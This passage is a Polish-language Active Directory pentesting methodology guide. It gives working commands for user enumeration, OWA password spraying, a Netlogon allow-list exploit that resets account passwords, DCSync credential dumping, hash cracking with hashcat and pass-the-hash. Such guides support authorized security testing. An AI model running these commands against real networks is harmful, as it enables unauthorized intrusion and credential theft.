# <span class="translation-source-anchor" id="active-directory-methodology"></span>Metodyka Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Podstawowe informacje

**Active Directory** to podstawowa technologia, która umożliwia **administratorom sieci** sprawne tworzenie i zarządzanie **domenami**, **użytkownikami** i **obiektami** w sieci. Zaprojektowano ją z myślą o skalowalności, co ułatwia organizowanie dużej liczby użytkowników w zarządzalne **grupy** i **podgrupy** oraz kontrolowanie **uprawnień dostępu** na różnych poziomach.

Struktura **Active Directory** składa się z trzech głównych warstw: **domen**, **drzew** i **lasów**. **Domena** obejmuje zbiór obiektów, takich jak **użytkownicy** lub **urządzenia**, które współdzielą wspólną bazę danych. **Drzewa** to grupy takich domen połączonych wspólną strukturą, a **las** to zbiór wielu drzew, połączonych za pomocą **relacji zaufania**, tworzących najwyższą warstwę struktury organizacyjnej. Na każdym z tych poziomów można określić konkretne **uprawnienia dostępu** i **komunikacji** .

Kluczowe pojęcia związane z **Active Directory** obejmują:

1. **Katalog** – zawiera wszystkie informacje dotyczące obiektów Active Directory.
2. **Obiekt** – oznacza jednostki w katalogu, w tym **użytkowników**, **grupy** lub **foldery udostępnione**.
3. **Domena** – pełni funkcję kontenera dla obiektów katalogu; w ramach jednego **lasu** może współistnieć wiele domen, z których każda utrzymuje własny zbiór obiektów.
4. **Drzewo** – grupa domen współdzielących wspólną domenę główną.
5. **Las** – najwyższy poziom struktury organizacyjnej w Active Directory, składający się z kilku drzew połączonych **relacjami zaufania** .

**Usługi domenowe Active Directory (AD DS)** obejmują szereg usług kluczowych dla scentralizowanego zarządzania siecią i komunikacji w jej obrębie. Należą do nich:

1. **Usługi domenowe** – centralizują przechowywanie danych i zarządzają interakcjami między **użytkownikami** a **domenami**, w tym funkcjami **uwierzytelniania** i **wyszukiwania** .
2. **Usługi certyfikatów** – nadzorują tworzenie, dystrybucję i zarządzanie bezpiecznymi **certyfikatami cyfrowymi**.
3. **Usługi lekkich katalogów** – obsługują aplikacje korzystające z katalogów za pośrednictwem **protokołu LDAP**.
4. **Usługi federacyjne katalogów** – zapewniają funkcję **jednokrotnego logowania** , umożliwiając uwierzytelnianie użytkowników w wielu aplikacjach internetowych w ramach jednej sesji.
5. **Zarządzanie prawami** – pomaga chronić materiały objęte prawami autorskimi, regulując ich nieuprawnione rozpowszechnianie i wykorzystanie.
6. **Usługa DNS** – kluczowa dla rozpoznawania **nazw domen**.

Szczegółowe wyjaśnienie znajdziesz tutaj: [**TechTerms – definicja Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Uwierzytelnianie Kerberos**

Aby dowiedzieć się, jak **zaatakować AD** , musisz dobrze **zrozumieć** **proces uwierzytelniania Kerberos**.\
[**Przeczytaj tę stronę, jeśli nadal nie wiesz, jak to działa.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Ściąga

Możesz skorzystać z wielu [https://wadcoms.github.io/](https://wadcoms.github.io), aby szybko sprawdzić, jakie polecenia można uruchomić w celu enumeracji/eksploatacji AD.

> [!WARNING]
> Komunikacja Kerberos zwykle **wymaga w pełni kwalifikowanej nazwy domenowej (FQDN)** , aby klient mógł uzyskać bilet dla prawidłowego SPN. Uzyskanie dostępu do maszyny za pomocą adresu IP zazwyczaj powoduje użycie NTLM zamiast Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Rozpoznanie Active Directory (bez poświadczeń/sesji)

Jeśli masz dostęp do środowiska AD, ale nie masz żadnych poświadczeń/sesji, możesz:

- **Przeprowadzić test penetracyjny sieci:**
  - Przeskanować sieć, znaleźć maszyny i otwarte porty, a następnie spróbować **wykorzystać podatności** lub **pozyskać poświadczenia** (na przykład [drukarki mogą być bardzo interesującymi celami](ad-information-in-printers.md)).
  - Enumeracja DNS może ujawnić informacje o kluczowych serwerach w domenie, takich jak serwery WWW, drukarki, udziały, VPN, multimedia itp.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Zapoznaj się z ogólną [**metodologią testów penetracyjnych**](../../generic-methodologies-and-resources/pentesting-methodology.md), aby dowiedzieć się więcej o tym, jak to zrobić.
- **Sprawdź, czy usługi SMB dopuszczają dostęp anonimowy lub jako Guest** (nie zadziała to w nowoczesnych wersjach systemu Windows):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Bardziej szczegółowy przewodnik po enumeracji serwera SMB znajdziesz tutaj:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Przeprowadź enumerację LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Bardziej szczegółowy przewodnik po enumeracji LDAP znajdziesz tutaj (zwróć **szczególną uwagę na dostęp anonimowy**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Zatruj sieć**
  - Pozyskaj poświadczenia, [**podszywając się pod usługi za pomocą Respondera**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Uzyskaj dostęp do hosta, [**wykorzystując atak typu relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Pozyskaj poświadczenia, **udostępniając** [**fałszywe usługi UPnP za pomocą evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Pozyskaj nazwy użytkowników/imiona i nazwiska z dokumentów wewnętrznych, mediów społecznościowych i usług (głównie internetowych) w środowisku domenowym, a także z publicznie dostępnych źródeł.
  - Jeśli znajdziesz pełne imiona i nazwiska pracowników firmy, możesz wypróbować różne **konwencje tworzenia nazw użytkowników (**[**przeczytaj to**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Najczęstsze konwencje to: _ImięNazwisko_, _Imię.Nazwisko_, _ImiNaz_ (po 3 litery z każdego), _Imi.Naz_, _INazwisko_, _I.Nazwisko_, _NazwiskoImię_, _Nazwisko.Imię_, _NazwiskoI_, _Nazwisko.I_, 3 _losowe litery i 3 losowe cyfry_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Enumeracja użytkowników

- **Anonimowa enumeracja SMB/LDAP:** Zobacz strony [**testy penetracyjne SMB**](../../network-services-pentesting/pentesting-smb/index.html) i [**testy penetracyjne LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Enumeracja za pomocą Kerbrute**: Gdy **zostanie podana nieprawidłowa nazwa użytkownika** , serwer odpowie kodem **błędu Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, co pozwala ustalić, że nazwa użytkownika jest nieprawidłowa. **Prawidłowe nazwy użytkowników** spowodują otrzymanie odpowiedzi **TGT w komunikacie AS-REP** albo błędu _KRB5KDC_ERR_PREAUTH_REQUIRED_, wskazującego, że użytkownik musi przejść wstępne uwierzytelnianie.
- **Brak uwierzytelniania w MS-NRPC**: Użycie poziomu uwierzytelniania = 1 (brak uwierzytelniania) wobec interfejsu MS-NRPC (Netlogon) na kontrolerach domeny. Metoda wywołuje funkcję `DsrGetDcNameEx2` po powiązaniu z interfejsem MS-NRPC, aby sprawdzić, czy użytkownik lub komputer istnieje, bez użycia poświadczeń. Narzędzie [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) implementuje ten rodzaj enumeracji. Wyniki badań można znaleźć [tutaj](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Serwer OWA (Outlook Web Access)**

Jeśli w sieci znajdziesz jeden z tych serwerów, możesz również przeprowadzić **enumerację użytkowników za jego pośrednictwem**. Możesz na przykład użyć narzędzia [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Listy nazw użytkowników znajdziesz w [**tym repozytorium GitHub**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) oraz w tym ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Powinna być jednak znana **lista osób pracujących w firmie** z etapu rozpoznania, który należało przeprowadzić wcześniej. Mając imię i nazwisko, można użyć skryptu [**namemash.py**](https://gist.github.com/superkojiman/11076951), aby wygenerować potencjalnie prawidłowe nazwy użytkowników.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Nadużycie listy dozwolonych kanałów Netlogon podatnych na ataki (Onelogon)

Nawet po załataniu **Zerologon** na kontrolerze domeny jawnie umieszczone na liście dozwolonych konta nadal mogą być narażone na **starsze/podatne zachowanie bezpiecznego kanału Netlogon**. Ryzykowną konfiguracją jest obiekt GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** lub odpowiadająca mu wartość rejestru **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Ta wartość jest **deskryptorem zabezpieczeń SDDL** (zobacz [Deskryptory zabezpieczeń](security-descriptors.md)). Można zaatakować każde konto lub grupę, którym przyznano odpowiedni wpis ACE na liście DACL. Na przykład `O:BAG:BAD:(A;;RC;;;WD)` w praktyce umieszcza **wszystkich** na liście dozwolonych.

Praktyczny przebieg działań operatora:

1. **Zidentyfikuj podmioty na liście dozwolonych** , sprawdzając zarówno **SYSVOL/GPO** , jak i **aktywny rejestr kontrolera domeny**.
2. **Rozwiąż identyfikatory SID** znalezione w SDDL do rzeczywistych użytkowników/komputerów AD i nadaj priorytet **kontom komputerów kontrolerów domeny**, **kontom relacji zaufania** oraz innym uprzywilejowanym maszynom.
3. Wielokrotnie próbuj **uwierzytelniać się przez MS-NRPC / Netlogon** jako konto z listy dozwolonych.
4. Po odgadnięciu prawidłowej wartości wykorzystaj **ustawianie hasła Netlogon** , aby zresetować hasło docelowego konta (publiczny PoC ustawia je na pusty ciąg).<sup>[[9]](#references)[[10]](#references)</sup>

Szybka wstępna analiza / przykłady laboratoryjne z publicznie dostępnego artefaktu:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **Skaner** jest przydatny, ponieważ efektywna lista dozwolonych może znajdować się w **SYSVOL**, w **rejestrze** albo w obu tych miejscach.
- Sama ścieżka exploita jest istotna, ponieważ **nie wymaga uprawnień administratora domeny** po zidentyfikowaniu podatnego konta.
- Przejęcie **konta komputera kontrolera domeny** , takiego jak `DC$`, jest szczególnie niebezpieczne, ponieważ zresetowanie tego hasła może bezpośrednio otworzyć drogę do szerszego **przejęcia AD** .
- **Możliwość przeprowadzenia ataku brute force** zależy od trybu: publicznie dostępny artefakt opisuje metodę meet-in-the-middle, atak brute force **24-bitowy** w przypadku dostępności innego konta komputera oraz wolniejsze warianty **32-bitowe** .

Uwagi dotyczące wykrywania i wzmacniania zabezpieczeń:

- Przeprowadź audyt zasad listy dozwolonych i usuń z niej wszystko poza tymczasowymi, wyraźnie wymaganymi wyjątkami zapewniającymi zgodność.
- Monitoruj zdarzenia **System** na kontrolerach domeny: **5827/5828/5829/5830/5831** , aby wykrywać przypadki, w których podatne połączenia Netlogon są odrzucane, wykrywane lub jawnie dozwolone przez zasady.
- Traktuj konta na liście `VulnerableChannelAllowList` jako **wysokiego ryzyka** , dopóki zależność od starszego rozwiązania nie zostanie usunięta.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Znajomość jednej lub kilku nazw użytkowników

OK, znasz już prawidłową nazwę użytkownika, ale nie masz haseł... Spróbuj więc:

- [**ASREPRoast**](asreproast.md): Jeśli użytkownik **nie ma** atrybutu _DONT_REQ_PREAUTH_ , możesz **zażądać wiadomości AS_REP** dla tego użytkownika, która będzie zawierać dane zaszyfrowane przy użyciu pochodnej jego hasła.
- [**rozpylanie haseł**](password-spraying.md): Wypróbujmy **najczęściej używane hasła** dla każdego z wykrytych użytkowników — być może ktoś używa słabego hasła (pamiętaj o zasadach haseł!).
  - Pamiętaj, że możesz też **przeprowadzić rozpylanie haseł na serwerach OWA** , aby spróbować uzyskać dostęp do serwerów pocztowych użytkowników.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Zatruwanie LLMNR/NBT-NS

Możesz **uzyskać** pewne **skróty** do złamania, **zatruwając** niektóre protokoły **sieciowe**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Przekaźnik NTLM

Enumeracja Active Directory dostarcza nazw użytkowników, identyfikatorów poczty e-mail i wzorców nazewnictwa, potencjalnych nazw hostów oraz usług, które można skłonić do uwierzytelnienia. Wykorzystaj te informacje, aby zidentyfikować możliwe [**ataki typu relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM i potencjalne ścieżki do środowiska AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Rozpoznanie i kontrola podatności na ataki relay w NetExec oparte na obszarach roboczych

- Użyj **obszarów roboczych `nxcdb`** , aby przechowywać stan rozpoznania AD osobno dla każdego zlecenia: `workspace create <name>` tworzy bazę SQLite dla każdego protokołu w lokalizacji `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap itd.). Przełączaj widoki za pomocą `proto smb|mssql|winrm`, a zebrane dane uwierzytelniające wyświetlaj poleceniem `creds`. Po zakończeniu ręcznie usuń poufne dane: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Szybkie wykrywanie hostów w podsieci za pomocą **`netexec smb <cidr>`** ujawnia **domenę**, **kompilację systemu operacyjnego**, **wymagania dotyczące podpisywania SMB** oraz **uwierzytelnianie anonimowe**. Komputery z oznaczeniem `(signing:False)` są **podatne na ataki relay**, natomiast kontrolery domeny często wymagają podpisywania.
- Generuj **nazwy hostów w /etc/hosts** bezpośrednio z wyników NetExec, aby ułatwić namierzanie:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Gdy podpisywanie blokuje **przekaźnik SMB do kontrolera domeny** , nadal sprawdź konfigurację **LDAP** : `netexec ldap <dc>` wskazuje na `(signing:None)` / słabe powiązanie kanału. Kontroler domeny z wymaganym podpisywaniem SMB, ale wyłączonym podpisywaniem LDAP, pozostaje podatnym celem dla **przekaźnika do LDAP** , umożliwiającym nadużycia takie jak **RBCD bez SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Wycieki danych uwierzytelniających z drukarek po stronie klienta → masowa weryfikacja poświadczeń domenowych

- Interfejsy drukarek i stron WWW czasami **osadzają w kodzie HTML zamaskowane hasła administratora**. Wyświetlenie źródła strony lub użycie narzędzi deweloperskich może ujawnić tekst jawny (np. `<input value="<password>">`), umożliwiając dostęp przez Basic Auth do repozytoriów skanów i wydruków.
- Pobrane zadania drukowania mogą zawierać **dokumenty wdrożeniowe w postaci tekstu jawnego** z hasłami przypisanymi poszczególnym użytkownikom. Podczas testów zachowaj zgodność par:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Kradzież poświadczeń NTLM

Jeśli możesz **uzyskać dostęp do innych komputerów lub udziałów** jako **użytkownik anonimowy lub gość** , możesz **umieścić pliki** (np. plik SCF), które po uzyskaniu do nich dostępu **wyzwolą uwierzytelnianie NTLM względem Ciebie** , dzięki czemu możesz **ukraść** **wyzwanie NTLM** , aby je złamać:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Ataki Hash Shucking i NT-Candidate

**Hash shucking** traktuje każdy posiadany już skrót NT jako kandydujące hasło dla innych, wolniejszych formatów, których materiał kluczowy jest wyprowadzany bezpośrednio ze skrótu NT. Zamiast łamać metodą brute force długie hasła w biletach Kerberos RC4, wyzwaniach NetNTLM lub poświadczeniach z pamięci podręcznej, przekazujesz skróty NT do trybów NT-candidate w Hashcat i pozwalasz mu sprawdzić ponowne użycie hasła bez poznawania tekstu jawnego. Jest to szczególnie skuteczne po przejęciu domeny, gdy można zebrać tysiące aktualnych i historycznych skrótów NT.<sup>[[5]](#references)</sup>

Użyj metody shucking, gdy:

- Masz zbiór skrótów NT z DCSync, zrzutów SAM/SECURITY lub magazynów poświadczeń i chcesz sprawdzić, czy hasła są ponownie używane w innych domenach/lasach.
- Przechwycisz materiał Kerberos oparty na RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), odpowiedzi NetNTLM albo dane DCC/DCC2.
- Chcesz szybko potwierdzić ponowne użycie długich, niemożliwych do złamania haseł i natychmiast wykonać ruch boczny przez Pass-the-Hash.

Ta technika **nie działa** w przypadku typów szyfrowania, których klucze nie są skrótami NT (np. Kerberos etype 17/18 AES). Jeśli domena wymusza używanie wyłącznie AES, musisz wrócić do standardowych trybów łamania haseł.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Tworzenie zbioru skrótów NT

- **DCSync/NTDS** – Użyj `secretsdump.py` z opcją historii, aby pobrać jak największy zbiór skrótów NT (oraz ich poprzednie wartości):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Wpisy historii znacznie poszerzają pulę kandydatów, ponieważ Microsoft może przechowywać do 24 poprzednich skrótów na konto. Więcej sposobów na pobieranie sekretów NTDS znajdziesz tutaj:

{{#ref}}
dcsync.md
{{#endref}}

- **Zrzuty pamięci podręcznej punktów końcowych** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (lub Mimikatz `lsadump::sam /patch`) wyodrębnia lokalne dane SAM/SECURITY i buforowane logowania domenowe (DCC/DCC2). Usuń duplikaty i dodaj te skróty do tej samej listy `nt_candidates.txt`.
- **Śledź metadane** – Zachowaj nazwę użytkownika/domeny, z której pochodzi każdy skrót (nawet jeśli lista słów zawiera tylko zapis szesnastkowy). Dopasowane skróty od razu wskazują, który podmiot ponownie używa hasła, gdy Hashcat wyświetli trafionego kandydata.
- Preferuj kandydatów z tego samego lasu lub zaufanego lasu; zwiększa to szansę na dopasowanie podczas shuckingu.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Tryby kandydatów NT w Hashcat

| Typ skrótu                                | Tryb hasła | Tryb kandydatów NT |
| ---------------------------------------- | ------------- | ----------------- |
| Buforowane poświadczenia domeny (DCC)          | 1100          | 31500             |
| Buforowane poświadczenia domeny 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ — uwierzytelnianie wstępne      | 7500          | _N/A_             |
| Odpowiedź TGS-REP Kerberos 5, typ szyfrowania 23 (Kerberoasting) | 13100         | 35300             |
| Kerberos 5, typ 23 AS-REP               | 18200         | 35400             |

Notes:

- Dane wejściowe kandydatów NT **muszą pozostać surowymi skrótami NT w formacie 32 znaków szesnastkowych**. Wyłącz silniki reguł (bez `-r` i bez trybów hybrydowych), ponieważ modyfikowanie uszkadza materiał klucza kandydata.
- Te tryby nie są z natury szybsze, ale przestrzeń kluczy NTLM (~30 000 MH/s na M3 Max) jest ~100 razy szybsza niż Kerberos RC4 (~300 MH/s). Testowanie wyselekcjonowanej listy NT jest znacznie tańsze niż przeszukiwanie całej przestrzeni haseł w wolnym formacie.
- Zawsze używaj **najnowszej kompilacji Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`), ponieważ tryby 31500/31600/35300/35400 zostały udostępnione niedawno.<sup>[[7]](#references)</sup>
- Obecnie nie ma trybu NT dla AS-REQ Pre-Auth, a typy AES (19600/19700) wymagają hasła w postaci jawnej, ponieważ ich klucze są wyprowadzane przez PBKDF2 z haseł UTF-16LE, a nie z surowych skrótów NT.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Przykład – Kerberoast RC4 (tryb 35300)

1. Przechwyć bilet TGS RC4 dla docelowego SPN, używając użytkownika z niskimi uprawnieniami (szczegóły znajdziesz na stronie Kerberoast):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Sprawdź bilet, używając listy NT:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat wyprowadza klucz RC4 z każdego kandydata NT i weryfikuje obiekt `$krb5tgs$23$...`. Trafienie potwierdza, że konto usługi używa jednego z istniejących skrótów NT.

3. Natychmiast przejdź do PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   W razie potrzeby możesz później opcjonalnie odzyskać hasło w postaci jawnej za pomocą `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Przykład – buforowane poświadczenia (tryb 31600)

1. Zrzut buforowanych danych logowania ze skompromitowanej stacji roboczej:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Skopiuj wiersz DCC2 dotyczący interesującego użytkownika domeny do pliku `dcc2_highpriv.txt` i sprawdź go:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Udane dopasowanie ujawnia znany już na Twojej liście skrót NT, co dowodzi, że użytkownik z pamięci podręcznej ponownie używa hasła. Użyj go bezpośrednio do PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) albo złam go metodą brute force w szybkim trybie NTLM, aby odzyskać tekst hasła.

Dokładnie ten sam sposób postępowania dotyczy odpowiedzi na wyzwanie NetNTLM (`-m 27000/27100`) i DCC (`-m 31500`). Po zidentyfikowaniu dopasowania możesz uruchomić atak relay, PtH przez SMB/WMI/WinRM albo ponownie złamać skrót NT offline za pomocą masek lub reguł.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Enumeracja Active Directory Z użyciem poświadczeń/sesji

Na tym etapie musisz **przejąć poświadczenia lub sesję prawidłowego konta domenowego.** Jeśli masz prawidłowe poświadczenia lub powłokę użytkownika domenowego, **pamiętaj, że wcześniej wymienione opcje nadal umożliwiają przejęcie innych użytkowników**.

Zanim rozpoczniesz uwierzytelnioną enumerację, poznaj **problem podwójnego przeskoku Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Rozpoznanie

Przejęcie konta to **ważny krok w ocenie domeny**, ponieważ umożliwia uwierzytelnioną **enumerację Active Directory**:

W przypadku [**ASREPRoast**](asreproast.md) możesz teraz znaleźć wszystkich potencjalnie podatnych użytkowników, a w przypadku [**Password Spraying**](password-spraying.md) możesz uzyskać **listę wszystkich nazw użytkowników** i wypróbować hasło przejętego konta, puste hasła oraz nowe, obiecujące hasła.

- Możesz użyć [**wiersza polecenia, aby przeprowadzić podstawowe rozpoznanie**](../basic-cmd-for-pentesters.md#domain-info)
- Możesz też użyć [**PowerShella do rozpoznania**](../basic-powershell-for-pentesters/index.html), co będzie bardziej skryte
- Możesz również [**użyć powerview**](../basic-powershell-for-pentesters/powerview.md), aby pozyskać bardziej szczegółowe informacje
- Kolejnym znakomitym narzędziem do rozpoznania w Active Directory jest [**BloodHound**](bloodhound.md). Jest **niezbyt skryte** (w zależności od użytych metod zbierania danych), ale **jeśli Ci to nie przeszkadza** , zdecydowanie warto go wypróbować. Sprawdź, gdzie użytkownicy mogą łączyć się przez RDP, znajdź ścieżki do innych grup itd.
  - **Inne zautomatyzowane narzędzia do enumeracji AD to:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**rekordy DNS usługi AD**](ad-dns-records.md), ponieważ mogą zawierać interesujące informacje.
- **Narzędziem z interfejsem graficznym** , którego możesz użyć do enumeracji katalogu, jest **AdExplorer.exe** z pakietu **SysInternal** Suite.
- Możesz też przeszukać bazę LDAP za pomocą **ldapsearch** , aby znaleźć poświadczenia w polach _userPassword_ i _unixUserPassword_, a nawet w notatkach użytkownika _description_ i _info_ . Nieopisany ciąg przypominający hasło w polu _info_ jest jedynie potencjalnym kandydatem: osobno potwierdź jego przeznaczenie i ważność, a treści notatek pomijaj w standardowych wynikach enumeracji. Więcej metod opisano w [artykule „Password in AD User comment” w PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment).
- Gdy masz odpowiednie uprawnienia, przejrzyj **dostępne** skrypty logowania do domeny i mapowania dysków w lokalizacjach `\\<dc>\NETLOGON` lub `\\<dc>\SYSVOL\<domain>\scripts`. [Microsoft opisuje](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) rolę udziału NETLOGON jako katalogu skryptów. Najpierw wyświetl nazwy, a następnie sprawdź tylko istotne, czytelne skrypty, nieprzekraczające ustalonego limitu rozmiaru; podczas standardowej enumeracji nie zrzucaj zawartości całego udziału ani nie wyświetlaj wartości poświadczeń. Wywołanie PowerShella [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **nie** chroni hasła wpisanego dosłownie w skrypcie. Samo wywołanie nie dowodzi, że sekret jest zakodowany na stałe: prześledź rzeczywiste dane wejściowe, a następnie osobno zweryfikuj konto, ważność poświadczeń i uprawnienia. Skrypt domenowy służy do zdalnego przeglądu udziałów i jest odrębny od enumeracji lokalnego hosta.
- Jeśli używasz **Linuksa**, możesz również przeprowadzić enumerację domeny za pomocą [**pywerview**](https://github.com/the-useless-one/pywerview).
- Możesz też wypróbować narzędzia automatyczne, takie jak:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Pobieranie listy wszystkich użytkowników domeny**

  Uzyskanie wszystkich nazw użytkowników domeny w systemie Windows jest bardzo łatwe (`net user /domain` ,`Get-DomainUser` lub `wmic useraccount get name,sid`). W systemie Linux możesz użyć: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` albo `enum4linux -a -u "user" -p "password" <DC IP>`

> Mimo że ta sekcja dotycząca enumeracji wydaje się krótka, jest najważniejszą częścią całości. Otwórz odnośniki (przede wszystkim do cmd, powershell, powerview i BloodHound), naucz się przeprowadzać enumerację domeny i ćwicz, aż nabierzesz wprawy. Podczas testów bezpieczeństwa będzie to kluczowy moment, w którym znajdziesz drogę do DA albo stwierdzisz, że nie da się nic zrobić.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Przewidywalne, wstępnie utworzone konta komputerów -> dostęp do hasła gMSA

